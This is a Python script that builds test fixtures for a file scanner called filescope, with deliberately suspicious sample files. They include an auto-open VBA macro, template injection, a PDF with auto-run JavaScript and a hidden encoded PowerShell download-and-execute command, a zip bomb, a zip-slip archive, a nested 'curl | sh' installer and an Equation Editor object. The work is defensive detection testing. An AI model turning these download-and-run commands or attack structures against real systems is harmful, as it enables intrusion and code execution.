#!/usr/bin/env python3
"""Builds the test fixtures in fixtures/ from scratch.

All samples are harmless: they carry the *structures* that filescope looks for (auto-run
macros, PDF actions, zip bombs, traversal names...) with payloads that only start calc.exe or
point at example.com. They are generated rather than collected so that their content is known
exactly.
"""
import hashlib
import io
import os
import random
import struct
import sys
import zipfile
import zlib

OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "fixtures")


# --------------------------------------------------------------------------- MS-OVBA compression
def ovba_compress(data: bytes) -> bytes:
    """[MS-OVBA] 2.4.1.3.6 compression with real LZ77 matching, chunk by chunk."""
    out = bytearray(b"\x01")
    for chunk_start in range(0, len(data), 4096):
        chunk = data[chunk_start:chunk_start + 4096]
        body = bytearray()
        pos = 0
        while pos < len(chunk):
            flag_index = len(body)
            body.append(0)
            flags = 0
            for bit in range(8):
                if pos >= len(chunk):
                    break
                # copy token split depends on the decompressed position in the chunk
                bits = max((pos - 1).bit_length(), 4) if pos > 1 else 4
                max_len = (0xFFFF >> bits) + 3
                max_off = 1 << (16 - bits)
                best_len, best_off = 0, 0
                for cand in range(max(0, pos - max_off), pos):
                    n = 0
                    while n < max_len and pos + n < len(chunk) and chunk[cand + n] == chunk[pos + n]:
                        n += 1
                    if n > best_len:
                        best_len, best_off = n, pos - cand
                if best_len >= 3:
                    token = ((best_off - 1) << (16 - bits)) | (best_len - 3)
                    body += struct.pack("<H", token)
                    flags |= 1 << bit
                    pos += best_len
                else:
                    body.append(chunk[pos])
                    pos += 1
            body[flag_index] = flags
        header = 0xB000 | (len(body) + 2 - 3)
        out += struct.pack("<H", header) + body
    return bytes(out)


# ------------------------------------------------------------------------ compound file writer
class Cfb:
    """Minimal [MS-CFB] version 3 writer: 512-byte sectors, mini stream for small streams."""

    def __init__(self):
        self.entries = []   # (path list, data or None for storage)

    def add(self, path, data=None):
        self.entries.append((path.split("/"), data))

    def build(self) -> bytes:
        SECT, MINI, CUTOFF = 512, 64, 4096
        # directory tree: storages hold children; siblings are chained through the right link
        root = {"name": "Root Entry", "type": 5, "children": {}, "data": b""}
        for parts, data in self.entries:
            node = root
            for i, p in enumerate(parts):
                last = i == len(parts) - 1
                if p not in node["children"]:
                    node["children"][p] = {"name": p, "type": 2 if last and data is not None else 1, "children": {}, "data": data if last else None}
                node = node["children"][p]
        flat = []

        def number(n):
            n["id"] = len(flat)
            flat.append(n)
            for c in n["children"].values():
                number(c)
        number(root)

        # streams: small ones go into the mini stream
        mini = bytearray()
        minifat = []
        big = []   # (entry, data)
        for e in flat:
            if e["type"] != 2:
                continue
            d = e["data"]
            e["size"] = len(d)
            if len(d) < CUTOFF:
                n = (len(d) + MINI - 1) // MINI or 1
                e["start"] = len(minifat)
                for k in range(n):
                    minifat.append(len(minifat) + 1 if k < n - 1 else 0xFFFFFFFE)
                mini += d + b"\0" * (n * MINI - len(d))
            else:
                big.append((e, d))

        sectors = []   # list of 512-byte blobs
        fat = []

        def put_chain(blob):
            n = (len(blob) + SECT - 1) // SECT or 1
            start = len(sectors)
            for k in range(n):
                sectors.append(blob[k * SECT:(k + 1) * SECT].ljust(SECT, b"\0"))
                fat.append(start + k + 1 if k < n - 1 else 0xFFFFFFFE)
            return start

        for e, d in big:
            e["start"] = put_chain(d)
        root["start"] = put_chain(bytes(mini)) if mini else 0xFFFFFFFE
        root["size"] = len(mini)
        minifat_start = put_chain(b"".join(struct.pack("<I", x) for x in minifat)) if minifat else 0xFFFFFFFE

        # directory entries: children of a storage as a right-linked list
        for e in flat:
            kids = list(e["children"].values())
            e["child"] = kids[0]["id"] if kids else 0xFFFFFFFF
            for a, b in zip(kids, kids[1:] + [None]):
                a["right"] = b["id"] if b else 0xFFFFFFFF
        dirblob = bytearray()
        for e in flat:
            name = e["name"].encode("utf-16-le") + b"\0\0"
            ent = bytearray(128)
            ent[0:len(name)] = name
            struct.pack_into("<H", ent, 0x40, len(name))
            ent[0x42] = e["type"]
            ent[0x43] = 1   # black
            struct.pack_into("<III", ent, 0x44, 0xFFFFFFFF, e.get("right", 0xFFFFFFFF), e["child"])
            struct.pack_into("<I", ent, 0x74, e.get("start", 0) if e["type"] != 1 else 0)
            struct.pack_into("<I", ent, 0x78, e.get("size", 0))
            dirblob += ent
        dir_start = put_chain(bytes(dirblob))

        # FAT sectors (append them, marking themselves as FATSECT)
        nfat = 1
        while (len(sectors) + nfat) > nfat * (SECT // 4):
            nfat += 1
        fat_start = len(sectors)
        fat += [0xFFFFFFFD] * nfat
        fat += [0xFFFFFFFF] * (nfat * (SECT // 4) - len(fat))
        fatblob = b"".join(struct.pack("<I", x) for x in fat)
        for k in range(nfat):
            sectors.append(fatblob[k * SECT:(k + 1) * SECT])

        hdr = bytearray(512)
        hdr[0:8] = bytes.fromhex("d0cf11e0a1b11ae1")
        struct.pack_into("<HHHH", hdr, 0x18, 0x3E, 3, 0xFFFE, 9)
        struct.pack_into("<H", hdr, 0x20, 6)
        struct.pack_into("<I", hdr, 0x2C, nfat)
        struct.pack_into("<I", hdr, 0x30, dir_start)
        struct.pack_into("<I", hdr, 0x38, CUTOFF)
        struct.pack_into("<II", hdr, 0x3C, minifat_start, len(minifat) * 4 // SECT + (1 if minifat else 0))
        struct.pack_into("<II", hdr, 0x44, 0xFFFFFFFE, 0)
        for i in range(109):
            struct.pack_into("<I", hdr, 0x4C + 4 * i, fat_start + i if i < nfat else 0xFFFFFFFF)
        return bytes(hdr) + b"".join(sectors)


def vba_project(modules):
    """VBA storage contents: compressed dir stream + compressed module streams."""
    rec = lambda i, d: struct.pack("<HI", i, len(d)) + d
    d = bytearray()
    d += rec(0x0001, struct.pack("<I", 1))                 # PROJECTSYSKIND: win32
    d += rec(0x0002, struct.pack("<I", 0x409))             # PROJECTLCID
    d += rec(0x0014, struct.pack("<I", 0x409))             # PROJECTLCIDINVOKE
    d += rec(0x0003, struct.pack("<H", 1252))              # PROJECTCODEPAGE
    d += rec(0x0004, b"Project")                           # PROJECTNAME
    d += rec(0x0005, b"") + rec(0x0040, b"")               # docstring
    d += rec(0x0006, b"") + rec(0x003D, b"")               # helpfile
    d += rec(0x0007, struct.pack("<I", 0))                 # helpcontext
    d += rec(0x0008, struct.pack("<I", 0))                 # libflags
    d += struct.pack("<HI", 0x0009, 4) + struct.pack("<IH", 1, 2) + b"\0" * 0   # PROJECTVERSION (quirky size)
    d += rec(0x000C, b"") + rec(0x003C, b"")               # constants
    d += rec(0x000F, struct.pack("<H", len(modules)))      # PROJECTMODULES
    d += rec(0x0013, struct.pack("<H", 0xFFFF))            # cookie
    streams = {}
    for name, source in modules:
        d += rec(0x0019, name.encode())
        d += rec(0x0047, name.encode("utf-16-le"))
        d += rec(0x001A, name.encode()) + rec(0x0032, name.encode("utf-16-le"))
        d += rec(0x001C, b"") + rec(0x0048, b"")
        d += rec(0x0031, struct.pack("<I", 0))             # MODULEOFFSET: source starts at 0
        d += rec(0x001E, struct.pack("<I", 0))
        d += rec(0x002C, struct.pack("<H", 0xFFFF))
        d += rec(0x0021, b"")                              # procedural module
        d += struct.pack("<HI", 0x002B, 0)                 # terminator
        streams[name] = ovba_compress(source.encode())
    d += struct.pack("<HI", 0x0010, 0)                     # end of dir
    return ovba_compress(bytes(d)), streams


MACRO_SOURCE = '''Attribute VB_Name = "ThisDocument"
Sub AutoOpen()
    ' harmless demonstration of an auto-run macro: starts the calculator
    Dim app As String
    app = Chr(99) & Chr(97) & Chr(108) & Chr(99) & ".exe"
    Shell app, vbNormalFocus
End Sub
'''


def macro_ole(with_word=True):
    dirs, streams = vba_project([("ThisDocument", MACRO_SOURCE)])
    c = Cfb()
    prefix = "Macros/" if with_word else ""
    if with_word:
        c.add("WordDocument", b"\xec\xa5" + b"\0" * 1500)
    c.add(prefix + "VBA/dir", dirs)
    c.add(prefix + "VBA/_VBA_PROJECT", b"\xcc\x61\xff\xff\x00\x00\x00")
    for n, s in streams.items():
        c.add(prefix + "VBA/" + n, s)
    c.add(prefix + "PROJECT", b'ID="{00000000-0000-0000-0000-000000000000}"\r\nDocument=ThisDocument/&H00000000\r\n')
    return c.build()


def write(name, data):
    with open(os.path.join(OUT, name), "wb") as f:
        f.write(data)


def ooxml(extra_files, rels_extra=""):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>')
        z.writestr("word/document.xml", '<?xml version="1.0"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body></w:document>')
        for n, d in extra_files.items():
            z.writestr(n, d)
    return b.getvalue()


def pdf(objects):
    """objects: list of (dict text, stream bytes or None). Object numbers start at 1."""
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, (d, s) in enumerate(objects, 1):
        offsets.append(len(out))
        if s is None:
            out += f"{i} 0 obj\n{d}\nendobj\n".encode()
        else:
            out += f"{i} 0 obj\n{d[:-2]} /Length {len(s)} >>\nstream\n".encode() + s + b"\nendstream\nendobj\n"
    xref = len(out)
    out += f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode()
    for o in offsets:
        out += f"{o:010d} 00000 n \n".encode()
    out += f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    return bytes(out)


def pe_sample():
    """A PE32+ image with a packer-like layout and process-injection imports. It is never run."""
    imports = ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "OpenProcess", "LoadLibraryA", "GetProcAddress"]
    idata_rva, text_rva = 0x2000, 0x1000
    # import directory, ILT, hint/name table, dll name
    desc_off = 0
    ilt_off = 40
    names_off = ilt_off + 8 * (len(imports) + 1)
    names = bytearray()
    ilt = bytearray()
    for f in imports:
        ilt += struct.pack("<Q", idata_rva + names_off + len(names))
        names += struct.pack("<H", 0) + f.encode() + b"\0"
        if len(names) % 2:
            names += b"\0"
    ilt += b"\0" * 8
    dll_off = names_off + len(names)
    idata = bytearray(struct.pack("<IIIII", idata_rva + ilt_off, 0, 0, idata_rva + dll_off, idata_rva + ilt_off) + b"\0" * 20)
    idata += ilt + names + b"KERNEL32.dll\0"
    idata = bytes(idata).ljust(0x200, b"\0")
    rnd = random.Random(7)
    text = bytes(rnd.getrandbits(8) for _ in range(0x1000))   # high entropy "packed" code
    dos = bytearray(0x80)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 0x80)
    coff = struct.pack("<4sHHIIIHH", b"PE\0\0", 0x8664, 2, 0x5F000000, 0, 0, 240, 0x22)
    opt = bytearray(240)
    struct.pack_into("<HBBIIIII", opt, 0, 0x20B, 14, 0, 0x1000, 0x200, 0, text_rva + 0x10, text_rva)
    struct.pack_into("<Q", opt, 24, 0x140000000)
    struct.pack_into("<II", opt, 32, 0x1000, 0x200)
    struct.pack_into("<HH", opt, 48, 6, 0)
    struct.pack_into("<II", opt, 56, 0x3000, 0x400)
    struct.pack_into("<HH", opt, 68, 3, 0x8160)
    struct.pack_into("<I", opt, 108, 16)
    struct.pack_into("<II", opt, 112 + 8, idata_rva, len(idata))
    sec = lambda n, vs, va, rs, rp, ch: struct.pack("<8sIIIIIIHHI", n, vs, va, rs, rp, 0, 0, 0, 0, ch)
    hdrs = bytes(dos) + coff + bytes(opt) + sec(b"UPX1", 0x1000, text_rva, 0x1000, 0x400, 0xE0000020) + sec(b".idata", 0x200, idata_rva, 0x200, 0x1400, 0xC0000040)
    return hdrs.ljust(0x400, b"\0") + text + idata


def inflate_cases():
    """Random and structured data compressed by zlib at every level and strategy."""
    rnd = random.Random(1)
    blobs = []
    texts = [b"", b"a", b"abc" * 1000, bytes(range(256)) * 20, b"\0" * 100000]
    for n in (1, 10, 100, 1000, 5000):
        texts.append(bytes(rnd.getrandbits(8) for _ in range(n)))
        texts.append(bytes(rnd.choice(b"ACGT") for _ in range(n)))
    out = bytearray()
    for t in texts:
        for level in (0, 1, 6, 9):
            for strategy in (zlib.Z_DEFAULT_STRATEGY, zlib.Z_FILTERED, zlib.Z_HUFFMAN_ONLY, zlib.Z_RLE, zlib.Z_FIXED):
                c = zlib.compressobj(level, zlib.DEFLATED, -15, 9, strategy)
                comp = c.compress(t) + c.flush()
                out += struct.pack("<II", len(comp), len(t)) + hashlib.sha256(t).digest() + comp
                blobs.append(1)
    return bytes(out), len(blobs)


def main():
    os.makedirs(OUT, exist_ok=True)
    write("macro.doc", macro_ole(True))
    write("macro.docm", ooxml({"word/vbaProject.bin": macro_ole(False)}))
    write("template-injection.docx", ooxml({
        "word/settings.xml": '<?xml version="1.0"?><w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>',
        "word/_rels/settings.xml.rels": '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        'Target="http://template.example.com/invoice.dotm" TargetMode="External"/></Relationships>'}))

    encoded = __import__("base64").b64encode("IEX (New-Object Net.WebClient).DownloadString('http://example.com/a.ps1')".encode("utf-16-le")).decode()
    script = f"Write-Output 'update'\r\npowershell -NoProfile -WindowStyle Hidden -EncodedCommand {encoded}\r\n".encode()
    js = b'var p = unescape("%41%42"); app.alert("hello"); eval("1+1");'
    write("javascript.pdf", pdf([
        ("<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R /Names << /EmbeddedFiles 6 0 R >> >>", None),
        ("<< /Type /Pages /Kids [3 0 R] /Count 1 >>", None),
        ("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>", None),
        ("<< /Type /Action /S /J#61vaScript /JS 5 0 R >>", None),
        ("<< /Filter /FlateDecode >>", zlib.compress(js)),
        ("<< /Names [(update.ps1) 7 0 R] >>", None),
        ("<< /Type /Filespec /F (update.ps1) /EF << /F 8 0 R >> >>", None),
        ("<< /Type /EmbeddedFile /Filter /FlateDecode >>", zlib.compress(script)),
        ("<< /Type /Annot /Subtype /Link /A << /S /URI /URI (http://phish.example.com/login) >> >>", None),
    ]))
    write("clean.pdf", pdf([
        ("<< /Type /Catalog /Pages 2 0 R >>", None),
        ("<< /Type /Pages /Kids [3 0 R] /Count 1 >>", None),
        ("<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>", None),
        ("<< /Filter /FlateDecode >>", zlib.compress(b"BT /F1 12 Tf 72 712 Td (Hello) Tj ET")),
    ]))

    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED, compresslevel=9) as z:
        z.writestr("zeros.bin", b"\0" * (20 << 20))
    write("bomb.zip", b.getvalue())

    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("readme.txt", "hello")
        z.writestr("../../../etc/cron.d/job", "* * * * * root /tmp/x\n")
    write("zipslip.zip", b.getvalue())

    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("install.sh", "#!/bin/sh\ncurl -s http://example.com/stage2 | sh\n")
    outer = io.BytesIO()
    with zipfile.ZipFile(outer, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("docs/notes.txt", "nothing to see")
        z.writestr("docs/inner.zip", inner.getvalue())
    write("nested.zip", outer.getvalue())

    eq = Cfb()
    eq.add("Equation Native", b"\x1c\x00\x00\x00\x02\x00" + b"\x41" * 64)
    ole2 = eq.build()
    ole1 = struct.pack("<II", 0x0501, 2) + struct.pack("<I", 11) + b"Equation.3\0" + struct.pack("<I", 0) + struct.pack("<I", 0) + struct.pack("<I", len(ole2)) + ole2
    write("equation.rtf", b"{\\rtf1\\ansi{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata " + ole1.hex().encode() + b"}}}")

    write("injector.exe", pe_sample())
    cases, n = inflate_cases()
    write("inflate_cases.bin", cases)   # small fixed set; the tests also compare against zlib live
    write("ovba_text.bin", MACRO_SOURCE.encode())
    write("ovba_compressed.bin", ovba_compress((MACRO_SOURCE * 40).encode()))
    print(f"fixtures written to {OUT} ({n} inflate cases)")


if __name__ == "__main__":
    sys.exit(main())
